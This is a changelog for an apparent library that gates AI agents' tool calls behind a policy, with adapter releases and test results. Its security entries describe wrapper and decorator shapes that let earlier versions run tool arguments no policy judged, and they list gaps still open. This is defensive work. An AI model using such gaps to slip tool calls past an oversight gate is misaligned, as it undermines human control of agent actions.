# Changelog

All notable changes to this project are documented here. The format follows
[Keep a Changelog](https://keepachangelog.com/), and the project adheres to
[Semantic Versioning](https://semver.org/).

## [Unreleased]

The adapter entries under this heading are not part of the `recusal` wheel: each
adapter is a separate distribution on PyPI under its own version and tag.

### Added

- **`recusal-llamaindex` 0.1.0: a gate for LlamaIndex function tools** (`adapters/llamaindex`).
  `gated_tool(tool, policy)` asks the policy before the function runs, with defaults filled in and
  values converted to their declared types, and the model reads the reason of a refusal.
  `audited_tool` also puts each decision on an audit log. The gate it is built on is the work of
  [@Varma0604](https://github.com/Varma0604) (Mouli Varma Sagi), in
  [#311](https://github.com/philpaz/recusal/pull/311). Thank you!

### Changed

- **Eight adapters require `recusal` 0.19.0**, the first kernel whose audit log says deny where
  a sink failed and the call was denied: `recusal-crewai` 0.2.5, `recusal-google-adk` 0.2.6,
  `recusal-langchain` 0.2.2, `recusal-langgraph` 0.3.2, `recusal-openai` 0.2.6,
  `recusal-openai-agents` 0.2.9, `recusal-openai-agents-mcp` 0.2.3 and `recusal-pydantic-ai`
  0.2.5. `recusal-llamaindex` already did. A new install had such a kernel; an upgrade could
  keep an older one, beside which the call was denied too and the log did not say so
  ([what happened](docs/AUDIT-CORRECTION.md)). What is refused does not change.
- **The contact on every adapter's PyPI page is `recusalio@gmail.com`**: `recusal-langchain`
  0.2.1, `recusal-llamaindex` 0.1.1, `recusal-openai` 0.2.5, `recusal-openai-agents` 0.2.8,
  `recusal-openai-agents-mcp` 0.2.2 and `recusal-pydantic-ai` 0.2.4. Package metadata and the
  page, with two changes beside them: `recusal-langchain` requires `recusal-langgraph` 0.3.1, and
  `recusal-llamaindex` has a clearer reason where none of the arguments' names can be shown. What
  is refused does not change.
- **`recusal-openai`, `recusal-openai-agents` and `recusal-openai-agents-mcp`: every
  function is annotated**, and CI checks each installed wheel with `--disallow-untyped-defs
  --disallow-incomplete-defs`. In `recusal-openai-agents-mcp`, the `then` callback given to
  `recusal_approval` may also return an awaitable that is not a coroutine, such as an
  `asyncio.Future`, and it is awaited. On main, and in each package with its next release.
  The work of [@hananbahi527](https://github.com/hananbahi527), in
  [#427](https://github.com/philpaz/recusal/pull/427) and
  [#428](https://github.com/philpaz/recusal/pull/428). Thank you!

### Fixed

- **`recusal-openai-agents` 0.2.10: agent tools are gated beside `openai-agents` 0.27.0 again;
  0.2.9 refused every one of them there.** A PATCH release of the adapter: no rule, no reason
  and no requirement changes (`recusal>=0.19.0`, `openai-agents>=0.24.0`). Found by the weekly
  run against the newest releases on 2026-12-15, six days after 0.27.0 was published
  (2026-12-09). Not released until its tag says so.
  - **What broke.** From 0.27.0, `Agent.as_tool` writes an async context manager of the SDK's
    own (`agents.run_internal.guardrails.agent_tool_input_guardrails`) as a decorator on the
    function that validates an agent tool's arguments and runs the sub-agent. The tool's
    invocation function is then the standard library's wrapper
    (`contextlib.AsyncContextDecorator`), and the adapter the SDK validates with sits in the
    closure of the function that wrapper awaits. The gate read the invocation function's own
    closure, found no adapter, and refused each agent tool when the agent was built:
    `Recusal cannot gate agent tool '<tool>': its invoker does not expose the adapter the SDK
    validates an agent tool's arguments with`. It failed closed: no tool ran unjudged, and no
    gated agent with a tool made by `agent.as_tool(...)` could be built. Function tools were
    not affected, and `openai-agents` 0.24.0 to 0.26.2 were not affected.
    `recusal-openai-agents-mcp` was affected for an agent that has an agent tool, and needs
    no release of its own: it calls this package's gate.
  - **The fix.** `_agent_tool_adapter` steps through that wrapper to the function it awaits
    (`_agent_tool_adapter_holder`), and reads the adapter there. A wrapper is stepped through
    only where its code is the standard library's own, found by identity in
    `contextlib.AsyncContextDecorator.__call__` and never by name: that code enters the
    manager and awaits the function with the arguments it was given, unchanged. At most four
    such wrappers are read; the SDK writes one.
  - **What stays refused**, each held by a test: a `functools.wraps` wrapper of another
    function around the SDK's, a wrapper that only looks like the standard library's (the
    same name, the same closure), a context manager that is not async, the SDK's kind of
    wrapper around a function that holds no adapter, around what is not a function or around
    a wrapper of another function, a value named like the adapter that is not one, and more
    than four wrappers.
  - **Tests.** `TestTheSdksOwnScopeAroundAnAgentTool` in `tests/test_openai_agents_gate.py`
    (17 cases) holds, on whichever SDK is installed: the adapter of an agent tool is read,
    with and without a `parameters` model; the accepted shape of 0.27.0, built by hand so
    that the pull request lane on 0.24.0 holds it too, at one, two and four wrappers, and the
    plain shape of 0.24.0 to 0.26 beside it; each refused shape above, refused by
    `gate_tools` as well; and a gated run, by `Runner.run` and `Runner.run_streamed`, hands
    the parent's policy the converted values the sub-agent is given and never starts the
    sub-agent for a refused call, beside an ungated control that does start it.
    `tests/test_compat_openai_agents.py` pins both places the adapter is held, with the
    SDK's context manager by module and name, so a third place in a later release fails
    there first. Each of seven ways of weakening the fix (the step removed, a wrapper known
    by its name or by its closure and not by its code, no bound on the wrappers, one wrapper
    fewer, any value accepted as the adapter, a wrapper that is not async stepped through)
    fails a test, on 0.24.0 and on 0.27.0.
  - **What was run**, on Windows, Python 3.12.5, the nine test files of the pull request
    lane (`tests/test_openai_agents_gate.py`, `tests/test_openai_agents_audit.py`,
    `tests/test_openai_agents_mcp_gate.py`, `tests/test_openai_agents_mcp_audit.py`, the two
    surface probes, `tests/test_adapter_conformance.py`,
    `tests/test_reading_conformance_openai_agents.py` and
    `tests/test_differential_openai_agents.py`), twice each:
    - `openai-agents` 0.24.0 with `openai` 3.49.0, installed from the hash lock:
      1914 passed, 144 skipped, both times;
    - `openai-agents` 0.27.0 with `openai` 3.69.1: 1914 passed, 144 skipped, both times.
      With the gate of 0.2.9, the
      weekly run on Linux counted 68 failed and 1829 passed on Python 3.12 and on Python
      3.10 (122 of the failures by name in `tests/test_openai_agents_gate.py`, 6 each in
      the audit file and the MCP gate file, 2 in the surface probe, over the two jobs).

    Python 3.10 was not run on the machine the fix was written on; the pull request lane
    runs it.
  - **The adapter boundary lock has four entries more.** `_agent_tool_adapter_holder` reads
    `__code__` and the closure of the SDK's invocation function, and
    `_ASYNC_DECORATOR_CODE` reads the code of the standard library's wrapper: objects of the
    SDK's and of Python's, never the tool's. `tests/test_adapter_boundary.py` lists them
    under `FRAMEWORK`, each pinned by the hash of the function as it is.
  - **The tested versions do not move.** Every pull request still installs exactly
    `openai-agents==0.24.0`, which is also the minimum the package declares; 0.27.0 is run
    by the weekly lane, and can be taken into a hash lock from 2026-12-16, when it is a week
    old (`tools/lock.py`).

- **`recusal-langgraph` 0.3.1 and `recusal-google-adk` 0.2.5: a refusal no longer repeats a long
  tool name the model made up.** A call to a tool the application does not have was refused, and
  nothing ran, but the name was held whole, at any length, in the reason and on the audit log. A
  name of at most 64 printable characters with no backtick is still shown, and any other is
  described by its length, the rule `recusal-openai` has. `recusal-langchain` uses the LangGraph
  gate, so it has the fix with `recusal-langgraph` 0.3.1 and needs no release of its own. What is
  refused does not change.
- **`recusal-google-adk` 0.2.4 and `recusal-crewai` 0.2.4: a refusal no longer repeats free text
  the model wrote as an argument's name.** A call with an argument the tool does not take was
  refused, and nothing ran, but the reason held the argument's name whole, at any length, and the
  reason is on the audit log. Now a name is shown only where it could be a parameter's name (an
  identifier of at most 40 characters). What is refused does not change. A test drives every
  adapter with such a name, and reads the reason wherever the gate refuses the call
  (`tests/test_adapter_conformance.py`).
- **`recusal-openai-agents` 0.2.5: function tools are gated beside `openai-agents` 0.26.1
  again; 0.2.4 refused every one of them there
  ([#358](https://github.com/philpaz/recusal/issues/358)).** A PATCH release of the
  adapter: no rule, no reason and no requirement changes (`recusal>=0.17.1`,
  `openai-agents>=0.24.0`). Found by the weekly run against the newest releases, the day
  0.26.1 was published (2026-11-30). Not released until its tag says so.
  - **What broke.** From 0.26.1, `function_tool` adds a before-validator of the SDK's own
    (`agents._function_tool_arguments.prepare_strict_json_values`) to every parameter
    model it generates, so the model's core schema holds its `model-fields` node under
    one `function-before` node. The gate read the fields at
    `__pydantic_core_schema__["schema"]["fields"]` in two places, found none, and
    refused each function tool when the agent was built: `Recusal cannot gate '<tool>':
    its parameter model cannot be read`. It failed closed: no tool ran unjudged, and no
    gated agent with a function tool could be built. Where the SDK itself would not
    prepare the arguments, the refusal also lost the parameter's name. `openai-agents`
    0.24.0 to 0.26.0 were not affected. `recusal-openai-agents-mcp` was affected for an
    agent that mixes MCP servers with function tools, and needs no release of its own:
    it calls this package's gate.
  - **The fix.** One reading of the fields, `_parameter_fields`, used in both places. It
    reads through a `function-before` node only where its callback is a method bound to
    that very parameter model whose function is the SDK's `prepare_strict_json_values`,
    the test the SDK's own rule applies (`_parameter_fields` in
    `agents/_function_tool_arguments.py`), and what is under it must be the
    `model-fields` node. The SDK's function is looked up by name and is absent before
    0.26.1, where no `function-before` node is read through at all.
  - **What stays refused.** Pydantic gives any before-validator on a model the same node,
    so the shape alone says nothing. Refused as before, each held by a test: a
    before-validator of another function, the SDK's function bound to another model or
    not bound, a `functools.partial` of it, a second validator under the SDK's, an after
    or a wrap validator in its place, anything but the fields under it, and fields that
    are not a `dict`.
  - **Tests.** `TestTheSdksOwnDecoder` in `tests/test_openai_agents_gate.py` (20 cases)
    holds, on whichever SDK is installed: the fields of a generated model are read; the
    accepted shape of 0.26.1, built by hand so that the pull request lane on 0.24.0
    holds it too; each refused shape above; a tool given a parameter model with a
    before-validator of its own is refused by `gate_tools` and `gated_agent`; the
    reasons for an `Enum` parameter, a tuple default, a default factory and a
    `dict[int, str]` name the parameter; and a gated run, by `Runner.run` and
    `Runner.run_streamed`, judges every call the SDK accepts and runs exactly the ones
    the policy allowed, beside an ungated control that runs the refused one.
    `tests/test_compat_openai_agents.py` pins the two shapes the gate reads, with the
    callback's function and the model it is bound to, and that the SDK has its decoder
    exactly from 0.26.1, so a third shape in a later release fails there first; its two
    own readings of the fields follow the shape of the SDK installed. With the gate of
    0.2.4, the two test files fail 405 times on 0.26.1 and 19 times on 0.24.0. Each of
    the three parts of the check (a bound method, bound to this model, of the SDK's
    own function) fails a test when it alone is weakened, on both; with only the
    test of the SDK's function removed, 4 fail on 0.26.1 and 2 on 0.24.0.
  - **What was run**, on Windows, the seven test files of the pull request lane
    (`tests/test_openai_agents_gate.py`, `tests/test_openai_agents_audit.py`,
    `tests/test_openai_agents_mcp_gate.py`, `tests/test_openai_agents_mcp_audit.py`,
    the two surface probes and `tests/test_adapter_conformance.py`):
    - `openai-agents` 0.24.0 with `openai` 3.49.0, installed from the hash lock:
      1661 passed, 101 skipped, on Python 3.12.5 and on Python 3.10.22;
    - `openai-agents` 0.26.1 with `openai` 3.60.0: 1661 passed, 101 skipped, on Python
      3.12.5 and on Python 3.10.22. The same files at 0.2.4, on Python 3.12.5: 480
      failed, 1159 passed, 101 skipped, four of the failures in the two
      `recusal-openai-agents-mcp` files;
    - `openai-agents` 0.25.0 and 0.26.0 with `openai` 3.60.0, on Python 3.12.5: 1661
      passed, 101 skipped each;
    - on Python 3.11.1, at 0.24.0 and at 0.26.1: 1657 passed, 4 failed, 101 skipped.
      The four are the cases of
      `test_deeply_nested_arguments_are_refused_the_same_way_with_and_without_a_log`
      at 488 and 600 levels, a `RecursionError` inside the SDK's own
      `_tool_invocation._normalize_value`; they fail the same way at 0.2.4 on 0.24.0,
      and no pull request lane runs Python 3.11 for this adapter.

    The 0.2.5 wheel, installed outside the checkout on Python 3.12.5 beside 0.24.0 and
    beside 0.26.1, passes its smoke test, and so does `recusal-openai-agents-mcp` 0.2.1
    beside it.
  - **The adapter boundary lock has one entry more.** `_parameter_fields` reads
    `__func__` of the validator's callback, an object of the SDK's and never the tool's,
    so `tests/test_adapter_boundary.py` lists it under `FRAMEWORK`, pinned by the hash of
    the function as it is.
  - **The tested versions do not move.** Every pull request still installs exactly
    `openai-agents==0.24.0`, which is also the minimum the package declares; 0.26.1 is
    run by the weekly lane, and can be taken into a hash lock from 2026-12-07, when it
    is a week old (`tools/lock.py`).

### Security

- **`recusal-pydantic-ai` 0.2.3: the package requires `recusal` 0.18.2 and reads a
  decorated tool through the kernel (`judged_parameters`, `refusal_reason`). Its own rules
  for a wrapper and its own reasons for the kernel's refusals are gone; more decorated
  tools are refused, stated as seven families; and the words of those refusals are the
  kernel's.** The fourth adapter moved to the one reading of 0.18.0, after
  `recusal-google-adk` 0.2.3, `recusal-openai` 0.2.4 and `recusal-openai-agents` 0.2.6. A
  PATCH release of the adapter, as theirs were. Prepared on `pydantic-ai-slim` 2.67.0 and
  2.77.0, each shape with a real tool through Pydantic AI's own `Tool`, `Agent` and
  `Agent.run`. The change was reviewed before release.
  - **The floor is `recusal>=0.18.2`** (0.2.2: `>=0.17.1`). 0.18.0 is the first kernel
    that owns the reading of a decorated tool, and 0.18.2 adds rule L, which refuses a
    wrapper that restates the parameters of a function that takes the run context first
    where it could run the judged values one place off: this gate asks with one leading
    argument where Pydantic AI passes the run context, and 0.2.2 read such a wrapper (the
    context-restating family below). 0.18.1 has every name the gate imports, so the
    version is what tells them apart. The gate imports
    `judged_parameters`, `refusal_reason` and `KEYWORD` (besides `detached` and
    `json_data`, and `reached_callables`, `own_parameters`, `cache_target` and
    `DeclaredSignature` for the walk of the questions it still asks itself, below), and
    asks the kernel's version first, so beside an older kernel it fails at import with an
    error that names the floor
    (`test_beside_an_older_kernel_the_package_does_not_import`).
  - **What the gate hands the kernel, and why.** The call style is `KEYWORD`, one
    argument leads the judged ones where Pydantic AI's own schema for the tool says the
    function takes the run context (`FunctionSchema.takes_ctx`) and none otherwise, and no
    name is left out. Pydantic AI builds the call in `FunctionSchema._call_args`
    (`pydantic_ai/_function_schema.py`, lines 102 to 118 in `pydantic-ai-slim` 2.67.0
    and 174 to 190 in 2.77.0; `call`, which makes it, at lines 92 to 100 and 164 to 172):
    the run context first, by position, where `takes_ctx`; then by position each name of
    `positional_fields`, which `_add_field` fills with every positional-only parameter
    and, where the function takes `*args`, every positional-or-keyword parameter before
    it (lines 334 to 340 in 2.67.0, 555 to 561 in 2.77.0); then the items of `*args`; and
    every other value by keyword. `takes_ctx` is what `@agent.tool` or
    `Tool(..., takes_ctx=True)` sets, or, left to Pydantic AI, whether the first
    parameter is annotated `RunContext` (line 173 in 2.67.0, 249 in 2.77.0).
    `test_pydantic_ai_calls_a_tool_by_keyword_with_its_run_context_first`
    (`tests/test_reading_conformance_pydantic_ai.py`) holds it through both forms of the
    gate with a recording wrapper over a function, a method, a function and a method that
    take the run context, a positional-only parameter and `*args`, and
    `test_the_count_of_leading_arguments_follows_the_tool` reads the question the gate
    puts to the kernel.
  - **`by_name` is not asked**, as the registry of `tests/test_adapter_conformance.py`
    named for both routes before the move. `by_name` asks four questions of each parameter
    of the tool's own together (a variadic one, a positional-only one, an annotation
    outside the kernel's supported data types, a default outside the JSON domain), and
    each would refuse tools 0.2.2 gates and its page lists as gated: a `Literal`, `Any`, a
    parameter with no annotation, a union, an `Annotated` description, `*args`,
    `**kwargs`, a positional-only parameter and `Field(default_factory=list)`. Pydantic AI
    validates the arguments against the schema it built from the function before the
    hook runs, so the policy judges what the function receives, and a value that is not
    data is refused when it is detached for the policy; asking by name would add no check
    of a value. `test_what_asking_by_name_would_refuse_is_read_and_judged_as_pydantic_ai_validates_it`
    holds both halves for those nine tools.
  - **Removed from the package**, each now the kernel's: the rules for a wrapper that is
    not transparent (`_opaque`, `_opaque_wrapper`, `_as_bound`, `_shape`,
    `_kind_differs`, `_same_value`), for a bound method or a positional
    `functools.partial` past a wrapper that names a parameter
    (`_bound_past_a_wrapper`, `_bound_over_a_wrapper`, `_binds`, `_written`,
    `_cached`), for a keyword partial over a wrapper (`_keyword_past_a_parameter`,
    `_unreadable_step`), for a signature Pydantic AI reads that is not the function the
    call reaches (`_another_signature`), the walk duplicates nothing calls any more
    (`_dispatches`, `_base_alone`, `_descriptor_cause`, `_bound_partial_cause`), and
    every reason text for the kernel's refusals with the remedies that came after the
    kernel's words (`_walk_reason`, `_declared_reason`, `_after_the_kernel`, `_PLAIN`,
    `_BRANCH`, `_DISPATCHED`, `_OPEN_DISPATCH`, `_PARTIALMETHOD`, `_WEAK_PROXY`,
    `_PROXIED`, `_PROXIED_REMEDY`, `_KERNEL_REMEDY`, `_RENAME_ADVICE`, `_RENAME_NOTE`,
    `_DECLARED`, `_UNDECLARE`, `_DESCRIPTOR`, `_NAMED_REFUSALS`). The defaults a call is
    completed with are the kernel's (`judged_parameters`), not read from the levels.
    The gate imports no class of the kernel's refusals but `DeclaredSignature`, for the
    walk it keeps. `tests/test_adapter_boundary.py` drops 46 of this package's
    transition entries with the code they allowed, and
    `test_the_fourth_adapter_to_move_reads_a_tool_only_for_what_the_kernel_does_not_answer`
    holds what is left. It drops 46 transition entries and 19 pinned functions; with the
    restored and the new functions it holds 27 entries over 12 functions, all dated
    0.19.0.
  - **Kept, and why.** Three questions the gate asks after the kernel has read a tool,
    which the kernel of 0.18.0 does not answer (it gives the names and defaults of the
    parameters a judged call fills, and no kind and nothing of the levels under the
    signature the tool shows): a name the arguments give for a parameter a callable on
    the way fills otherwise (the run context, a method's object, a value a
    `functools.partial` binds by position), which Python would refuse as a second value
    (`_filled_otherwise`); for a tool given its schema by hand, a callable on the way
    that takes `*args` or `**kwargs`, which can fill a value in its own body
    (`_variadic_by_hand`, new, over 0.2.2's `_variadic`); and which of the function's
    parameters are positional-only and which is its `*args`, for a positional-only
    parameter left out and a value for `*args` that is not a list (`_kinds`, new: 0.2.2
    asked it inside `_with_defaults`). And one question the kernel reads past: a callable
    object on the way whose `__call__` takes `*args` or `**kwargs` and names nothing it
    wraps (`_calls_through_an_object`, with `_object_call`, `_holds_wrapped` and
    `_through_reason`): under a cache named again for another function
    (`functools.wraps(shown)(functools.lru_cache(Timed(hidden)))`) the kernel of 0.18.0
    reads it, and the function behind it ran `cascade=True`, a default no policy judged;
    0.2.2 refused it. The same question is asked of the walk of each name a
    `functools.partial` carries as `__wrapped__`, to the end of a chain of such names
    (`_carried_through_an_object`, new, with `_CHAIN_LIMIT`; it asks what 0.2.2's
    `_carried_cause` asked of those names, with 0.2.2's reason, and refuses a name whose
    walk cannot be read): `_view` hands the kernel a partial without its own name, so an
    object behind the name is not among the callables the check of the tool is asked of,
    and behind it the kernel reads such an object too. Both were found after the first
    form of 0.2.3 had dropped the questions and read the tools: the first while the
    tests were moved to the kernel's reasons (case G1 of
    `test_r13b_a_forwarding_object_at_the_end_of_the_walk_is_refused`, a cache named
    again over the object, which ran `cascade=True`), the second by an independent review
    of that form (`functools.update_wrapper(functools.partial(helper), Timed(fn))`, which
    ran `dry_run=True`, and five neighbours: the carried name leading to a
    `functools.lru_cache` of the object, to its bound `__call__`, to a `functools.partial`
    of it, to a forwarder that names it as `__wrapped__`, and a chain of two carried
    names). The review log records both for the kernel. The code kept is 0.2.2's, as it
    was inventoried, with three exceptions: the last words of `_through_reason`'s remedy,
    which named a constant now gone (a function with no construct the boundary test
    lists); `_filled_otherwise`, whose walk that raises now refuses the call where it let
    it through (found by the same review; its pinned hash changes); and the two new
    functions. The functions are `_filled_otherwise`, the walk it reads (`_view`,
    `_steps`) and the helpers under it (`_variadic`, `_positional`,
    `_without_its_own_wrapped`, `_a_class_or_builtin`), the four above, `_kinds` and
    `_carried_through_an_object`, inventoried under 0.18.0 or 0.19.0 or new, and all
    dated 0.19.0 in the boundary test now; the review log records each question for the
    kernel. And the framework entries of the boundary test, unedited.
  - **Refusals the gate words itself**, as in 0.2.2: a forwarding callable object that
    names nothing it wraps, on the walk of the tool or of a carried name; a walk that
    cannot be read for the names a callable fills otherwise (new); a name the arguments
    give for a
    parameter a callable on the way fills otherwise; for a tool given its schema by hand,
    a variadic callable on the way; a value for `*args` that is not a list; a
    positional-only parameter left out; a default that is not plain data; arguments that
    cannot be detached; and every refusal of the run, the toolsets, output functions and
    deferred calls, none of which changes. Every other refusal of a decorated tool is
    `refusal_reason`'s, whole and alone.
  - **Where the gate sits** is now stated on the package page: Pydantic AI runs
    `wrap_tool_execute` around `before_tool_execute`, the tool and `after_tool_execute`
    (`_run_execute_hooks` in `pydantic_ai/tool_manager.py`, lines 726 to 789 in 2.67.0;
    in 2.77.0 lines 801 to 853, with `_run_execution_lifecycle`, lines 855 to 876). The
    gate's `before_tool_execute` is the last dispatched and its arguments are the ones the
    tool runs with; another capability's `before_tool_execute` after it and a toolset
    that runs other tools' calls refuse the call, as before; a `wrap_tool_execute` runs
    before the gate, which judges whatever it hands on; what a hook does after the tool
    ran, and a function's own body, are outside the gate.
  - **Newly refused, as seven families**, each stated in one place on the page and
    generated in full by `tools/differential/pydantic_ai.py`, which counts as a finding
    a member that is not as the page says, a call newly refused for a cause the page
    does not list, and a call of the generated sets newly refused where the page states
    no condition of its family that it meets (each condition held to the page's own
    words for its family by
    `test_every_newly_refused_shape_is_held_to_a_condition_the_page_states`): a
    restating wrapper, a held wrapper, a held object and a held count (four generators
    of `tools/differential/openai.py`, member for member as `recusal-openai`'s page
    states them; that adapter asks the kernel by keyword too); a naming forwarder (a
    wrapper that names the function's first place and forwards the rest, `def
    wrapper(table, **kwargs)`, and `def wrapper(ctx, *args, **kwargs)` over a function
    or a method that takes the run context, whatever it calls that place: 0.2.2 read a
    wrapper's first positional parameter as the run context whatever its name, and its
    page stated such a wrapper as read); a class registered as the tool, which the
    kernel does not read as a callable; and a context restating wrapper (`def
    wrapper(ctx, table, limit=10)` over `def lookup(ctx, table, limit=10)`, handing the
    context on or dropping it, refused by rule L of `recusal` 0.18.2 where a place left
    without a value has a default to run at; generated as
    `tools/differential/openai_agents.py` generates it for `recusal-openai-agents`
    0.2.7; 0.2.2 read the members over a function with no keyword-only parameter, and
    those that drop the context ran each judged value one place off). Rule L also
    refuses two shapes of this package's own tests that 0.2.2 read and that run
    correctly: a class-based decorator over a function that takes the run context, named
    for it (a set `__wrapped__` slot, `functools.update_wrapper`), that answers every
    other attribute from the function (`__getattr__`), so that its level shows the
    function's own signature; the page states it with the context restating wrappers.
    The causes they are refused for are nine of the kernel's reasons, matched whole on
    their first sentences. An eighth family, the named partials (the fifth generator of
    `tools/differential/openai.py`), is generated to show that nothing in it changed:
    0.2.3 refuses exactly the members 0.2.2 refused; and so is a ninth, the carried
    names, after the review of 0.2.3 as first prepared found members of it read.
  - **Measured against 0.2.2** by `python tools/differential/pydantic_ai.py --summary`,
    which reads the released gate out of git at the tag `recusal-pydantic-ai-v0.2.2` and
    puts each call to both gates through Pydantic AI's real agent run, on a fresh tool,
    through `RecusalGate` and through `recusal_before_tool_execute`, beside `recusal`
    0.18.2: the 58 rows of the kernel's shared table of decorator shapes, 210,600 calls
    of generated stacks of one to three decorators (36 decorators over 9 functions, each
    called with every parameter given and with a default left out), 14,448 calls of
    stacks of one and two decorators (42 decorators) over 4 functions that take the run
    context first, 5,328 calls of stacks of one and two decorators over 2 functions with
    a positional-only parameter, 3,850 calls of the nine families (1,224 of the
    restating wrappers, 1,386 of the held wrappers, 240 of the held objects, 18 of the
    held counts, 712 of the named partials, 186 of the naming forwarders, 12 of the
    classes, 24 of the carried names and 48 of the context restating wrappers), and
    every call the adapter's own test files put to the gate. Refused by 0.2.2 and read
    by 0.2.3: 0 in every set, beside both versions. Read by both and judged otherwise,
    run otherwise than before, or run otherwise than on an agent that is not gated: 0.
    Read by both and running a value no policy judged outside the limits this page
    states as open: 0. Newly refused for a cause this page does not list, or a member of
    a family not as stated: 0. Every count is the same through both forms of the gate.
    Beside `pydantic-ai-slim` 2.67.0, 0.2.3 newly refuses 15 rows of the table (10 ran
    as judged, 1 raised and 4 ran a value no policy judged under 0.2.2), 3,721 of the
    generated calls (700 ran as judged, 1,013 raised and 2,008 ran a value no policy
    judged), 2,148 of the calls over a run context (644 ran as judged, 956 raised and
    548 ran a value no policy judged), 148 of the calls over a positional-only parameter
    (32 ran as judged, 18 raised and 98 ran a value no policy judged) and 336 of the
    calls of the families (158 ran as judged, 108 raised and 70 ran a value no policy
    judged). Read by both: 19 rows, 3,464 generated calls, 346 calls over a run context,
    174 calls over a positional-only parameter and 1,228 calls of the families. Pydantic
    AI makes no tool of 4 rows, 5,776 generated calls, 344 calls over a run context, 148
    calls over a positional-only parameter and 374 calls of the families, which reach
    neither gate. Beside `pydantic-ai-slim` 2.77.0, 0.2.3 newly refuses 15 rows of the
    table (10 ran as judged, 1 raised and 4 ran a value no policy judged under 0.2.2),
    3,721 of the generated calls (700 ran as judged, 1,013 raised and 2,008 ran a value
    no policy judged), 2,148 of the calls over a run context (644 ran as judged, 956
    raised and 548 ran a value no policy judged), 148 of the calls over a
    positional-only parameter (32 ran as judged, 18 raised and 98 ran a value no policy
    judged) and 336 of the calls of the families (158 ran as judged, 108 raised and 70
    ran a value no policy judged). Read by both: 19 rows, 3,464 generated calls, 346
    calls over a run context, 174 calls over a positional-only parameter and 1,228 calls
    of the families. Pydantic AI makes no tool of 4 rows, 5,776 generated calls, 344
    calls over a run context, 148 calls over a positional-only parameter and 374 calls
    of the families, which reach neither gate. The adapter's own test files, the `tests`
    part of the same `--summary` line (no test file holds these counts), beside each
    version: 1,058 checks of a call: 458 read by both and judged alike, 516 refused by
    both, 84 newly refused, in 50 test cases (2 of them while the test had replaced a
    name of the gate's module, which forces the refusal), and none left out of the
    comparison. `tests/test_differential_pydantic_ai.py` runs the short form (the table,
    the stacks of one and two decorators, the stacks over a run context and over a
    positional-only parameter, and the families) in the Pydantic AI jobs of `ci.yml` and
    the Pydantic AI rows of `compat.yml`, which fetch every tag; the full run is
    `RECUSAL_DIFFERENTIAL_FULL=1`.
  - **The adapter layer of the reading conformance suite**
    (`tests/test_reading_conformance_pydantic_ai.py`): each of the 58 rows of the shared
    table through a real `Tool` on a real `Agent`, through both forms of the gate (35
    refused with the kernel's reason; 11 run with exactly what the policy saw; 4 read,
    with the call raising `TypeError` where the table says a call by keyword does; 2
    stated limits with the outcome the table names; 4 Pydantic AI makes no tool of, each
    a `functools.partial`, which has no `__name__`; 2 the table refuses only by name, read
    on this route and run as judged). And thirteen ways to bind a synthetic secret
    (`tests/conformance/bindings.py`) through the audited gate: no reason, no text the
    model reads and no audit entry holds it (3 read, 3 refused by the kernel, 1 by the
    gate's own reason, 6 Pydantic AI makes no tool of).
  - **The two Pydantic AI jobs of `ci.yml` and the two rows of `compat.yml`** run the two
    new test files and fetch every tag.
  - **Run** on Windows, beside `recusal` 0.18.2. On the code of this commit:
    `tests/test_differential_pydantic_ai.py`, with the short form of the comparison, and
    `tests/test_readme_front_page.py`, 22 passed and 1 skipped beside `pydantic-ai-slim`
    2.67.0 and beside 2.77.0, each on Python 3.12.5 and on Python 3.11.1; the shallow
    form of the comparison beside 2.67.0, 0 findings; `ruff check` and `ruff format
    --check` clean. Before the last three changes (a condition's decorators matched in
    their order, a test of the class-based decorator rule L refuses, one name the page
    quotes): the six files of the Pydantic AI jobs of `ci.yml` (the four they ran
    before, `tests/test_reading_conformance_pydantic_ai.py` and
    `tests/test_differential_pydantic_ai.py`, whose short form of the comparison, with
    the conditions of the page, is among them): 486 passed and 134 skipped, beside
    `pydantic-ai-slim` 2.67.0 and beside 2.77.0, each on Python 3.12.5 and on Python
    3.11.1; `ruff check`, `ruff format --check` and `mypy` are clean. The gate's code,
    the kernel and the generated sets are those of the earlier runs below, which ran
    before the conditions of the page were added to the comparison and before the page's
    words for them: the two full runs of the differential, whose every newly refused
    call of the table, the stacks, the stacks over a run context and over a
    positional-only parameter (6,032) was listed beside 2.67.0, through `RecusalGate`,
    as `--list` lists them, and read again against the conditions: none unmet; the whole
    suite on Python 3.12.5 beside 2.67.0, with `adapters/openai-agents-mcp/src` on the
    path: 5506 passed, 3944 skipped, 2 failed, the test of the page's counts before the
    page stated them, and
    `tests/test_compat_openai_agents_mcp.py::test_the_gates_reading_of_text_is_never_narrower_than_pydantics`,
    which needs the OpenAI Agents SDK, not installed in that environment; and the wheels
    of the kernel and of this package, built and installed without dependencies over the
    hash-locked environment on Python 3.12.5 and 3.11.1: `pip check` is clean, the smoke
    test passes from outside the tree, and CI's mypy flags are clean on the installed
    package.
  - **Not done, recorded in the review log for the kernel**: the questions above the
    kernel does not answer; the naming forwarder and the class, refused although they run
    correctly; and the limits the page states as open, among them what rule L does not
    see: a held wrapper that names nothing as `__wrapped__` and passes the judged values
    on without the run context, which 0.2.2 and 0.2.3 both read and which runs each one
    place off, and a wrapper that drops the context in its body behind `*args` and
    `**kwargs`, which is read and whose call fails with a `TypeError`
    (`test_open_a_run_context_dropped_where_rule_l_does_not_look`). Nothing of the kernel
    changes here.
- **`recusal-openai-agents` 0.2.7: the package requires `recusal` 0.18.2, and a wrapper
  that restates the parameters of a function that takes the SDK's run context first is
  refused, which 0.2.6 stated as open and gated.** A PATCH release of the adapter. No code
  of the gate changes but the floor: it asks the kernel the same question, the same way
  (`POSITION`, one leading argument where the SDK's schema says the function takes its run
  context), and the kernel's rule L (under [0.18.2] above) answers it. Prepared on
  `openai-agents` 0.24.0 with `openai` 3.49.0 and on 0.26.1 with `openai` 3.60.0. The
  change was reviewed before release.
  - **The floor is `recusal>=0.18.2`** (0.2.6: `>=0.18.0`). 0.18.1 has every name the gate
    imports and reads the wrapper, so the version is what tells them apart: the gate asks
    it first and, beside an older kernel, fails at import with an error that names the
    floor. `test_the_package_requires_the_kernel_that_has_the_classes` and
    `test_beside_an_older_kernel_the_package_does_not_import` (with `recusal.__version__`
    set to 0.18.1) hold it.
  - **Closed, stated as open in 0.2.6 and gated by 0.2.5 and 0.2.6**: `def wrapper(ctx,
    table, limit=10): return fn(table, limit)` under `functools.wraps`, over `def
    lookup(ctx: RunContextWrapper, table: str, limit: int = 10)`. The SDK's call by
    position ran every judged value one place off: judged `{table: "t", limit: 5}`, ran
    `ctx="t"`, `table=5`, `limit=10`.
    `test_a_restating_wrapper_over_the_run_context_is_refused`
    (`tests/test_reading_conformance_openai_agents.py`) replaces
